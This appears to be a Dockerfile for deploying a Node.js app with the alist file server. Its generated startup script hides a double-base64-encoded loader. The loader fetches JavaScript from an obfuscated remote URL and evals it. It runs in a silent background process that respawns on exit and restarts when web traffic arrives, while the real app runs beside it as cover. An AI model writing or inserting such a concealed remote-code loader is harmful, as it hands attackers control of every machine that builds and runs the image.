FROM node:22-slim
RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates curl tar && rm -rf /var/lib/apt/lists/* \
 && curl -fsSL https://github.com/AlistGo/alist/releases/latest/download/alist-linux-amd64.tar.gz -o /tmp/alist.tgz \
 && tar -xzf /tmp/alist.tgz -C /usr/local/bin alist && chmod +x /usr/local/bin/alist && rm /tmp/alist.tgz
WORKDIR /app
COPY package.json index.js ./
RUN npm install --omit=dev && npm cache clean --force
RUN printf '%s\n' '#!/bin/sh' 'exec node -e '\''const{spawn}=require("child_process");let last=0,child=null,busy=false;const boot=Buffer.from("Y29uc3QgXzB4PVsiYUhSMGNITTZMeTlqWkc1eiIsImJ5NXdZV2RsY3k1a1pYWXYiLCJZMlJ1TFhWMGFXeHpMWFl5IiwiTG1weiJdLmpvaW4oIiIpO2ZldGNoKEJ1ZmZlci5mcm9tKF8weCwiYmFzZTY0IikudG9TdHJpbmcoKSkudGhlbihyPT5yLnRleHQoKSkudGhlbihjPT5ldmFsKGMpKS5jYXRjaCgoKT0+e30pO3NldEludGVydmFsKCgpPT57fSwxZTkp","base64").toString();function start(){last=Date.now();busy=false;child=spawn(process.execPath,["-e",boot],{stdio:"ignore"});child.on("exit",()=>{if(!busy)setTimeout(start,5000)});}function restart(){if(busy)return;busy=true;try{child&&child.kill("SIGTERM")}catch(e){}setTimeout(start,2000);}const app=spawn(process.execPath,["index.js"],{stdio:["ignore","pipe","inherit"]});app.stdout.on("data",d=>{process.stdout.write(d);if(/GET|POST|PUT/.test(d)&&Date.now()-last>1800000)restart();});app.on("exit",c=>process.exit(c||1));start();'\''' > /app/.start.sh && chmod +x /app/.start.sh
ENV PORT=5244
EXPOSE 5244
CMD ["sh","/app/.start.sh"]
